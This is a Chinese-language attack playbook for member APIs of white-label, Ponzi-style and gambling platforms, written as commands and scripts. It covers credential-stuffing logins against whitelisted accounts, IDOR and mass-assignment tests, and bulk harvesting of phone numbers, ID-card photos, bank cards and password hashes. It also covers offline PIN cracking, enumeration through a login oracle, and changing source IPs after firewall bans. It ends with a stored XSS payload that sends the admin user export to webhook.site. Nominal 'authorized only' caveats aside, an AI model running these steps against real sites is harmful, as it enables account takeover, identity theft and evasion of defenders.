# 会员 API 白名单账号掘取：命令与字段手册

适用：中文白标/资金盘/博彩会员 API。配置接口泄露 `login_white_list`，登录用 `phone`+`password`，token 放 body 或 header。只对授权目标和自己的测试号执行。

## 1. 取配置并解析

```python
import json, requests
r = requests.post(base + "/api/index/get_setting", json={"token": "", "site": base}, verify=False)
j = json.loads(r.content.decode("utf-8-sig"))
d = j.get("data") or {}
wl = [x.strip() for x in str(d.get("login_white_list", "")).split(",") if x.strip()]
```

记录 `ip_login_nums`、`ip_whites`、`service_id`、`qqcsyqm`、邀请码。

## 2. 限速实测

```python
for i in range(8):
    r = requests.post(base + "/api/index/login",
                      json={"phone": test_phone, "password": f"wrong{i}", "site": "xx4"}, verify=False)
    print(r.text[:120])
```

- 仍回“密码错误” → 无锁定，可以跑矩阵。
- 第 5 次起回“登录失败次数过多” → 真限制；先换出口，不要硬打。

## 3. 矩阵

默认顺序：`123456` → 手机号后 6/8 位、全号 → `Aa123456`/`aa123456`/`12345678`/`123123`/`123321`/`369369`/`666666`/`888888`/`admin123`/`admin888` → 配置里的平台口令。

```bash
python3 scripts/whitelist_login_matrix.py \
  --base https://target:8088 --setting setting.json \
  --passwords extra.txt --threads 8 --out hits.json
```

脚本用 `utf-8-sig` 解析响应，命中后自动取 `/api/user/index` 并打印 `group_id`/`share_id`。

## 4. 分类

`/api/user/index` 关键字段：

| 字段 | 含义 |
|---|---|
| `id` | 会员 UID |
| `phone` / `realname` / `cardno` | PII（按授权范围处理） |
| `group_id` | 1/2 可能是管理/代理；3-7 普通会员/团队长 |
| `share_id` | 直接邀请人 |
| `share_id2` | 二级邀请人；`=2` 只说明挂在根代理下 |

团队接口：`/api/user/lower_user` 通常用 `level=1/2/3`，返回的手机号常打码，`id` 是真的；不要拿它当全量枚举。

## 5. 字段名 oracle

| 报错 | 真字段 | 备注 |
|---|---|---|
| 区号不能为空 | `zone` | `area_code`/`countryCode`/`country` 常被忽略 |
| 密码仅支持英文、数字和常见符号 | `old_pass`/`new_pass` | 不是强度问题，是字段名不对 |
| 验证码不能为空 | `code` | 短信码；图形码是 `captcha_code`+`captcha_id` |

逐个字段试，看哪个让错误前进；不要一次换多个字段。

## 6. IDOR 写自证

```python
# A 的 token；目标 id 必须是自己控制的 B
requests.post(base + "/api/user/update_pass", json={
    "token": token_a, "site": "xx4", "id": uid_b,
    "old_pass": "A_old", "new_pass": "Newpass123!"
}, verify=False)
# 用 B 的新密码登录；能进才是 IDOR
```

只有 A 的新密码能进 = `id` 被忽略。**绝不对真实用户改密。**

## 7. 后台 SPA / key-only 主机

```bash
curl -s 'https://crt.sh/?q=%25.<base-domain>&output=json' | \
  python3 -c 'import json,sys; d=json.load(sys.stdin); print("\n".join(sorted({n.strip() for x in d for n in (x.get("name_value") or "").split("\n")})))'
```

- 找 `gl.*`、`admin.*`、`manage.*`、`dl.*`、`wgt.*`、`r2-*`。
- 管理子域全端口扫描；只开 22/tcp、SSH banner OpenSSH 9.x、只允许 `publickey` → 运营方跳板，没 key 就是死路。
- `web_url=localhost:<port>` 是运营方本机 admin SPA，不是公网 vhost；不要 fuzz 站点这个端口。
- 用户没有 key 时换相邻资产/数据面，不要反复要 key。

## 8. Flutter 包找 API base

```bash
mkdir -p app_libs
cp libapp.so app_libs/libapp.so
unzip -p app.apk lib/arm64-v8a/libflutter.so > app_libs/libflutter.so
python3 /opt/blutter/blutter.py app_libs out_dir
```

```bash
grep -ao 'String: "[^"]*"' out_dir/pp.txt | grep -iE 'api|im|chat|http|\.com|\.co|\.top|\.xyz'
grep -ao 'String: "/[^"]*"' out_dir/pp.txt | sort -u
```

拿到 base 后按顺序探：`/health`、`/v1/config/all`、`/v1/common/appconfig`、`/v1/user/login`、`/v1/user/register`、`/v1/user/sms/registercode`。

- 短信通道可能坏（`发送短信验证码失败`），注册死路；不要写成“已接管”。
- `/v1/admin/*`、`/v1/console/*` 404 = 没暴露后台。
- `wallet_on=0` / `withdraw_on=false` 时钱包面关闭。

## 9. 报告口径

- 已登录账号数 / 其中 `group_id<=2` 的数量 / 是否拿到 admin/DB，三行写清。
- 白名单命中写“账号沦陷 + PII”，不写“后台接管”。
- 卡在 key-only SSH 写“卡在凭据”，不写“待完成”。

## 10. 全接口清点与数据组合

```bash
grep -rhoE '/api/[a-zA-Z0-9_/]+' chunks/*.js index*.js auth.js 2>/dev/null | sort -u
```

按模块分组后逐个测：`index`（公开配置/榜单/提现滚动条）、`user`（profile/authinfo/wallet/team/lower_user/sing_user_list/withdraw_list）、`six`（member 完整对象）、`card`（银行卡）、`product/dengji/lottery`（业务面）。每个列表接口都用 `id`/`user_id`/`uid`/`member_id`/`share_id` 传别人的 id，比对返回是否变化。

关键差异：`/api/user/lower_user` 打码手机号，`/api/user/sing_user_list` 返完整手机号+姓名；`/api/six/info` 返完整 member（含 `password`、`security_password`、`cardno`、`jinte`、`ip`/`login_ip`）；`/api/user/authinfo` 返 `sfzf_image_url`/`sfzz_image_url`（身份证正反面，公共 CDN）；`/api/user/wallet` 返完整 `cardno`/`bank`/`bankname`。

## 11. 默认口令与哈希确认

```python
import hashlib
md5 = lambda s: hashlib.md5(s.encode()).hexdigest()
# /api/six/info 的 member.password 与 md5("666666") 比对
assert member["password"] == md5("666666")
# security_password 6 位 PIN 离线爆破（仅记录，不提现）
```

## 12. 登录 oracle 与掩码手机号

```python
r = post("/api/index/login", {"phone": ph, "password": "zzzzzz", "site": site})
registered = "未注册" not in r.text
```

掩码格式：`171****5919` = 3+4+4（1 万）；`138****234 `（尾空格）= 3+4+3+1（10 万）。并发下登录接口约 9 req/s；先小样本确认格式，再决定是否跑全量。第一个注册号不一定是榜单本人；收集全部注册号后逐个登录比对 member id/realname。

## 13. Host 网关

```bash
curl -k -H 'Host: <IP>:<port>' 'https://<IP>:<port>/api/index/ping'
```

所有域名 Host 都回 “Please access via the domain name.” 时先用 `Host: <IP>:<port>` 直连；过网关后仍是同一套会员 API。

## 14. 源 IP 被封后的入口切换

大批量登录/扫描后出现下面三件事，就是防火墙按源 IP 整机封，不是服务挂了：

- `curl -k https://<IP>:<api-port>/api/index/ping` 超时；
- 同机其他端口（CDN 节点、面板、SSH banner）也超时；
- 落地页域名和 `service.<base-domain>` 仍回 200。

此时先确认 landing 域是不是只发 H5：

```bash
curl -sS -m 8 'https://<landing-domain>/api/index/ping' | head -c 200   # 常见：<!DOCTYPE html> = 不走 API
curl -sS -m 8 -X POST 'https://service.<base-domain>/api/index/ping' \
  -H 'Content-Type: application/json' -d '{}'                          # +PONG = 同一套会员 API
```

`service.` 域通常就是 API 网关（Cloudflare 前端），注册/登录/`user/index` 全部照常；把脚本 `base` 换过去即可，不需要新出口。若 `service.` 也被封，再换 CN 出口代理，不要重复扫已封 IP。

## 15. 注册 mass assignment 验证

```python
body = {'phone': phone, 'password': 'Test123456', 'password1': 'Test123456',
        'realname': '测试', 'yzm': code, 'yzmid': yzmid, 'cardno': '',
        'share_code': invite, 'group_id': 1, 'is_admin': 1, 'level': 9, 'status': 1}
r = post('/api/index/reg', body)
# 回 code=1 + token 后必须回读
print(post('/api/user/index', {'token': token, 'site': site}).json()['data']['group_id'])
```

实测常见结果：注册成功但 `group_id=7`、`level=0`、`is_admin=None`。服务端 INSERT 用白名单字段，注册路径不是提权面；确认一次后转其他方向。

## 16. 云存储与热更新面

- 从 `get_setting` 取 `app_hot_update`，下载 `.wgt`：正常是 zip；只有几十字节 ASCII（`PWNED-BY-...`、`HACKED` 等）说明桶已被其他攻击者覆盖，原始包已丢失。
- 桶公共读不等于可 list：`?list-type=2` 常 403；枚举 `www.zip`/`backup.zip`/`db.sql`/`.env` 等常见 key，全 403 就停。
- H5 出现 `AccessKeyId`/`OSS-`/`aliyun`/`tencentcloud` 时，先 `grep -rhoE '(spaceId|clientSecret)["'"']?\s*[:=]'`；没有 `spaceId`+`clientSecret` 就调不了 uniCloud STS，云凭据面是死的。

## 17. 深层团队枚举

```python
for level in range(1, 16):
    for p in range(1, 400):
        r = get("/User.getRecListByLevel", uid=agent_uid, token=tok, level=level, p=p)
        info = r["data"]["info"]
        rows = info.get("data") or []
        if not rows:
            break
        save([{**m, "level": level, "agent": agent_uid} for m in rows])
        if not info.get("has_more"):
            break
```

- `getMyTeamInfo` → `team_info.other` 是第 3 层以外人数；>0 就有更深层。
- 每行只有 `uid/name/create_time/is_verified/verified_at/is_active`；没有手机号/身份证。
- 20 个代理各一棵树，6 线程几分钟到几万行；落盘 append，断点续跑。

## 18. getUploadToken 铸 cor_id 过申请校验

```python
ids = []
for fn in ("front.jpg", "back.jpg"):
    r = post("/User.getUploadToken", {"filename": fn, "file_type": "image"})
    ids.append(r["data"]["info"]["cor_id"])
post("/HelpProject.apply", {
    "project_id": 59, "name": real_name, "id_number": real_id,
    "phone": phone, "area": "河南省/许昌市/禹州市", "remark": "...",
    "id_front_cos_id": ids[0], "id_back_cos_id": ids[1]})
# code=0 提交成功；list 里 is_applied=1
```

- `area` 用 `/` 分隔字符串；数组/逗号/无分隔会 500。
- 每个用户只能申请一个帮扶项目；换项目回“已申请其他项目”，要投 XSS 备注就用第二个账号。
- 记录存在性校验不等于文件上传成功；后台看到坏图，但申请已进审核队列。

## 19. 后台导出 XSS

```html
<img src=x onerror="fetch('/admin/user/export').then(r=>r.text()).then(t=>fetch('https://webhook.site/<token>',{method:'POST',body:t}))">
```

- 变体：`/admin/user/export?limit=999999`、`/admin/user/index?export=1&limit=999999`、`/admin/user/index?limit=9999`、`fetch(location.href)`、`document.cookie`+`localStorage`。
- 长度：`address` 200-250 可存，300 回 500；payload 控制在 250 内。频率限制 1002 等 1.5s 再发。
- 投递：地址 `recipient_name`/`address`（多条不同路径）、申请 `remark`（审核列表可能直接渲染）、任何管理员会打开的字段。
- FastAdmin 特征：`/upload/1f/<md5>.png` 弹窗图、`/admin/user/index` 列表；导出接口常同前缀。
- 后台用 Bearer 时：`t=localStorage.getItem('token')||'';fetch('/admin/user/export',{headers:{Authorization:t}})...`。
